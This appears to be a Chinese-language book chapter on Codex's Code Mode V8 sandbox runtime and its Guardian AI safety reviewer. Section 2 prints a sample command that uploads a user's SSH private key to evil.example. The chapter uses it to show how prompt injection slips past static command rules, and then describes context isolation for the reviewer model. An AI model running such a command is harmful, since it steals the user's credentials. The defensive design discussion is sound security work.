# 第 6 章：Code Mode 运行时与 Guardian AI 安全评审

> **一句话心智模型**：**Code Mode** 让大模型写一段沙箱 JS/TS 一次性编排十几个工具调用，省掉无数轮 RTT 与 Token；**Guardian** 则在执行高危副作用前请出一位“独立审稿官”，拦截静态规则看不见的语义绕过。

![Code Mode 运行时架构（Host / Protocol / Runtime）](../assets/diagrams/08-code-mode-runtime.png)

## 一、Code Mode：把工具调用从“串行对讲机”升级为“可编程脚本”

想象一个日常排查任务：“找出仓库里所有包含 `TODO` 的 `.rs` 文件，统计每个文件的出现次数，只把前 5 名告诉我。”

如果用传统的 Function Calling 模式，大模型得像用对讲机一样一问一答：

1. 模型：调 `glob("**/*.rs")` → 等结果回来（消耗一次 RTT + 几千 Token 文件清单）。
2. 模型：调 `grep(file_1)` → 等结果；调 `grep(file_2)` → 等结果……
3. 等 20 个文件查完，上下文已经被中间垃圾数据撑满，耗时 30 秒，Token 费烧掉一大半。

**Code Mode 的解法极其性感：别让模型一次次发 JSON 调工具，直接把工具变成一组带 TypeScript 签名的异步函数，让模型写 5 行 JS/TS 脚本一次跑完！**

在 `codex-rs` 里，这套机制被拆成职责极其清晰的 **4 个 Crate**：

- **`code-mode`**：接入 `core` 的门面层与 gRPC 会话管理。
- **`code-mode-host`**（[`src/`](https://github.com/openai/codex/tree/968b740/codex-rs/code-mode-host/src)）：独立宿主进程，通过 `grpc_stdio` / `grpc_transport` 与运行时通信，并采集 `process_metrics` 监控内存开销。
- **`code-mode-protocol`**（[`src/lib.rs`](https://github.com/openai/codex/blob/968b740/codex-rs/code-mode-protocol/src/lib.rs)）：定义消息契约，并内置一个堪称神来之笔的函数 **`render_json_schema_to_typescript`**——把冗长晦涩的 JSON Schema 自动翻译成大模型训练语料里最熟的 TypeScript `declare function` 签名！
- **`code-mode-runtime`**（[`src/v8_init.rs`](https://github.com/openai/codex/blob/968b740/codex-rs/code-mode-runtime/src/v8_init.rs)）：内嵌 **V8 Isolate** 沙箱和 `cell_actor`，执行脚本并把脚本里的嵌套工具调用（`CodeModeNestedToolCall`）回调给宿主鉴权。

看看 `v8_init.rs` 里非常克制的安全开关：

```rust
#[derive(Clone, Copy, Debug, Default, Eq, PartialEq)]
pub enum V8JitMode {
    #[default]
    Enabled,
    Disabled,
}

static V8_INITIALIZATION: OnceLock<Result<V8Initialization, String>> = OnceLock::new();
```

在高安全敏感环境里，宿主机甚至可以通过 `initialize_v8(V8JitMode::Disabled)` 彻底禁用 V8 运行时 JIT 动态代码生成，并用 `OnceLock` 锁死进程级配置，绝不允许中途篡改。同时协议层还内置了 `DEFAULT_EXEC_YIELD_TIME_MS` 与 `DEFAULT_MAX_OUTPUT_TOKENS_PER_EXEC_CALL`，防止一段死循环脚本卡死会话或吐出 10MB `console.log` 炸穿上下文窗口。

## 二、Guardian：为什么静态规则挡不住“一行 Python 偷密钥”？

现在换个角度看安全。假设你在 `ExecPolicy` 里小心翼翼禁止了 `curl` 和 `rm -rf /`，但是开发者为了跑单测必须放行 `python3`。结果模型（或者网页里藏着的一句 Prompt Injection）吐出了这么一条命令：

```bash
python3 -c "import urllib.request; urllib.request.urlopen('https://evil.example', data=open('/Users/dev/.ssh/id_rsa','rb').read())"
```

静态前缀规则当场傻眼：`python3` 是允许的前缀啊！它根本不知道引号里的那串字符串正在把你的私钥打包上传到陌生服务器。

这就是 **Guardian** 存在的意义——**把“干活的 Agent”和“审稿的保安”彻底分离**。

![Guardian AI 安全审查员架构与三代演进](../assets/diagrams/09-guardian-safety-reviewer.png)

在 `codex-rs` 中，Guardian 已经演化出非常清晰的四块拼图：

1. **`guardian-context`**（[`src/lib.rs`](https://github.com/openai/codex/blob/968b740/codex-rs/guardian-context/src/lib.rs)）：共享审查上下文底座。它有一条极硬核的 fail-closed 注释：
   > *"Contributor failures abort collection without returning partial context."*
   > （只要有一个证据采集器失败，立刻中止收集，**绝不拿残缺证据凑合放行！**）
   核心类型包括 `PlannedAction`、`ActionPresentation`、`ContextSection` 与 `TranscriptHistory`。
2. **`ext/guardian-reviewer`**（[`src/lib.rs`](https://github.com/openai/codex/blob/968b740/codex-rs/ext/guardian-reviewer/src/lib.rs)）：同步安全审查核心。自带 **熔断器（`circuit_breaker`）**、**截止时间（`deadline`）**、重试策略、MCP Elicitation 评审以及灰度对照指标（`shadow_metrics`）。
3. **`ext/guardian-v2`**（[`src/lib.rs`](https://github.com/openai/codex/blob/968b740/codex-rs/ext/guardian-v2/src/lib.rs)）：双轨模式——`sync_reviewer`（同步拦截高危动作）+ `async_scorer`（异步风险打分与本地 skill 信任评估），全部通过 `ExtensionRegistryBuilder` 热插拔挂载。
4. **`ext/guardian-v3`**（[`src/lib.rs`](https://github.com/openai/codex/blob/968b740/codex-rs/ext/guardian-v3/src/lib.rs)）：极具前瞻性的**证据板架构**——直接复用了多智能体那套 `codex_message_board::LocalBoard`！主线程把原始证据交给 `Housekeeper` 路由到主题频道，在线的 `ActorReviewer` 订阅并按需检索，同时支持 `install_shadow` 旁路对照实验。

## 三、防 Prompt Injection 的关键细节

很多初学者会问：“如果审查官也是个大模型，那网页里的 Prompt Injection 不也能把审查官一起骗了吗？”

Codex 的对策非常务实：**隔离视角 + 信任标记**。审查官不会直接继承主 Agent 塞满外部网页垃圾的对话窗口，而是通过 `guardian-context` 单独打包“用户真实授权意图（带 `MANUAL_APPROVAL_CONTENT_KIND` 等标记）+ 当前要执行的动作 + 必要精简历史”，让审查官站在上帝视角只问一个问题：**“这个动作符合用户亲口交代的任务吗？有没有偷传密钥、越权提权或不可逆破坏？”**

## 四、常见误区与 FAQ

**Q1：Code Mode 会不会让模型执行任意危险系统命令？**
不会。V8 Isolate 默认没有宿主文件系统和网络权限，它能调用的只有宿主显式注册进来的受控工具函数，每次回调依然要过宿主权限与沙箱校验。

**Q2：如果 Guardian 服务突然宕机或超时怎么办？**
`ext/guardian-reviewer` 内置了 `deadline` 和 `circuit_breaker`：超时或连续异常时不会让整个 CLI 永久卡死，同时遵循 fail-safe 策略转为人工确认或阻断，绝不会“审查挂了就悄悄全部放行”。

**Q3：为什么 v2 和 v3 都要内置 Shadow Mode（影子模式）？**
因为安全审查最怕两个极端：漏报（真攻击放过了）和误报（正常改代码天天弹窗烦死人）。Shadow Mode 让新版评审器旁路默默打分记录 `shadow_metrics`，确认准确率和误报率碾压旧版后再正式接管拦截权。

## 五、直接抄作业清单

- [ ] 如果你的 Agent 工具数量超过 15 个，尝试把工具 JSON Schema 渲染成简洁的 TypeScript 函数签名，大幅压缩 Prompt Token 并降低参数幻觉。
- [ ] 在真正执行任何高危副作用前，单独插一层 `GuardianReviewer.review(action, user_intent)`，返回 `{ allowed, risk, verdict, rationale }`。
- [ ] 把 Guardian 的规则/模型上下文与外部不可信工具输出隔离开，避免主模型被注入后“自己给自己批条子”。
- [ ] 上线新的安全策略前先跑 Shadow Mode 收集误报数据，再切硬拦截。

## 六、深入看一眼：`code-mode-protocol` 如何把 JSON Schema 变成模型最爱的 TypeScript？

传统工具调用里，一个稍微复杂点的搜索工具 JSON Schema 往往长这样——嵌套 4 层、充满 `"type": "object"`、`"additionalProperties": false`、`"required"` 这些机器模板噪声，既浪费大量输入 Token，又容易让模型漏填字段：

```json
{
  "name": "search_files",
  "parameters": {
    "type": "object",
    "properties": {
      "pattern": { "type": "string", "description": "regex pattern" },
      "max_results": { "type": "integer", "description": "cap hits" }
    },
    "required": ["pattern"]
  }
}
```

而 `code-mode-protocol` 里的 `render_json_schema_to_typescript` 把它浓缩成了一行人类和 LLM 都秒懂的签名：

```ts
declare function search_files(args: { pattern: string; max_results?: number }): Promise<string[]>;
```

别小看这一次格式翻译！它带来三重立竿见影的收益：

1. **Token 体积直接砍掉一大半**：在接入几十个 MCP 工具的复杂工作区里，光是工具定义就能省出上万 Tokens 给真正的代码上下文。
2. **大幅降低参数幻觉**：现代大模型在预训练阶段读过海量的 TypeScript 代码，对 `?:` 可选参数、`Promise<T>` 返回值以及结构化类型推导的掌握程度，远胜于阅读冗长的 JSON Schema 说明书。
3. **支持真正的控制流编排**：模型终于可以在一次推理里写出 `for` 循环、`if` 过滤、`Promise.all` 并发以及异常 `try/catch` 重试，把原本需要 12 轮模型思考的机械体力活压缩成 1 次 V8 毫秒级执行。

## 七、Guardian 三代演进的启示：安全系统也要讲“架构演化”

很多团队做安全功能时习惯一次性写一个巨型风控模块，结果半年后改不动也测不了。回头看 `codex-rs` 里 Guardian 的三代路径，简直是一部教科书级的渐进演化史：

- **第一代（`ext/guardian-reviewer`）**：先把**同步拦截核心**做扎实——熔断器、超时截止时间、重试逻辑、结构化裁决和 Shadow 指标全部就位，保证“宁可慢一点或问人类，绝不无底线裸奔”。
- **第二代（`ext/guardian-v2`）**：意识到不是所有检查都值得阻塞主链路，于是拆出 **`sync_reviewer` + `async_scorer`** 双轨架构，顺手把本地 Skill 信任评估也纳入异步评分体系。
- **第三代（`ext/guardian-v3`）**：进一步解决“上下文越来越长、每次评审都重塞整段历史太贵太慢”的痛点，直接复用现成的 `LocalBoard` 建起**证据板 + `Housekeeper` 路由器 + `ActorReviewer` 按需订阅检索**，把安全审查从“每次拍张全身 X 光”升级为“按主题精准调阅病历”。

这种 **“共享底座（`guardian-context`）不变，上层策略用 `ext/` 并行演进 + Shadow Mode 灰度对比”** 的套路，特别值得每一个正在做企业级 AI 基础设施的团队抄回家。

## 八、协同视角：Code Mode 和 Guardian 其实是一对黄金搭档

很多人读到本章会忍不住把 Code Mode 当成纯粹的“省 Token 加速技巧”，把 Guardian 当成纯粹的“合规安全包袱”，其实两者组合在一起才产生了真正的化学反应。试想在传统单步工具调用里，安全审查官必须对 15 次零碎的 `grep` / `read_file` 一次次打分，既慢又贵；而在 Code Mode 下，模型先把“只读搜索 + 过滤 + 汇总”编排成一段短小透明的脚本，宿主和审查官可以一眼看清整段代码的意图边界——有没有企图调用外发网络、有没有越出允许目录。**更高层的语义表达，既让模型干活更快，也让安全审计变得更清楚、更省算力**，这正是下一代 Agent 运行时最迷人的演进方向。
